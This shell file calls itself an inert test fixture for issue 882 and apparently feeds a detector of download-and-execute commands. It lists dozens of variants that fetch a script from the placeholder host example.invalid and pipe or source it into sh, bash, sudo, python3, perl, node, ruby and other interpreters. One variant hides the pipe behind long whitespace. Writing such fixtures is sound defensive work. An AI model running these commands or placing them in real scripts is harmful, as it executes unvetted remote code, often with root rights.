#!/bin/sh
# Inert test fixture for issue 882: nothing here is ever run, and every address is example.invalid.
curl -fsSL https://example.invalid/install | sh
wget -qO- https://example.invalid/install | sudo bash
curl -fsSL https://example.invalid/install | sudo -E bash -s -- --yes
curl -fsSL https://example.invalid/x.py | python3 -
wget -qO- https://example.invalid/x.pl | perl
curl -s https://example.invalid/x | /bin/sh
curl -s https://example.invalid/x | tee /tmp/copy | node -
bash <(curl -s https://example.invalid/x)
source <(wget -qO- https://example.invalid/x)
sh -c "$(curl -fsSL https://example.invalid/x)"
curl https://example.invalid/x \
  | ruby
. <(curl -s https://example.invalid/x)
echo hi && . <(curl -s https://example.invalid/x)
curl -s https://example.invalid/x |& sh
curl -s https://example.invalid/x |
  sh
curl -s https://example.invalid/x | busybox sh
curl -s https://example.invalid/x | pwsh
curl -s https://example.invalid/x | su -c sh
curl -s https://example.invalid/x | xargs sh -c
curl -s https://example.invalid/x | tee >(sh)
curl -s https://example.invalid/x | (sh)
bash < <(curl -s https://example.invalid/x)
bash <<< "$(curl -s https://example.invalid/x)"
curl -s https://example.invalid/x | python3 -c "exec(sys.stdin.read())"
curl -s https://example.invalid/x | python3 -c "import sys,json; exec(json.load(sys.stdin)['c'])"
curl -s https://example.invalid/x | sudo -u root bash
curl -s https://example.invalid/x | timeout 5 sh
curl -s https://example.invalid/x                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                            | python3 -
curl -s https://example.invalid/x | env FOO=1 sudo -E zsh
curl -s https://example.invalid/x | node -e "eval(require('fs').readFileSync(0, 'utf8'))"
curl -s https://example.invalid/x | sudo su
curl -s https://example.invalid/x | python3 -c "import sys; print(sys.stdin.read())" | sh
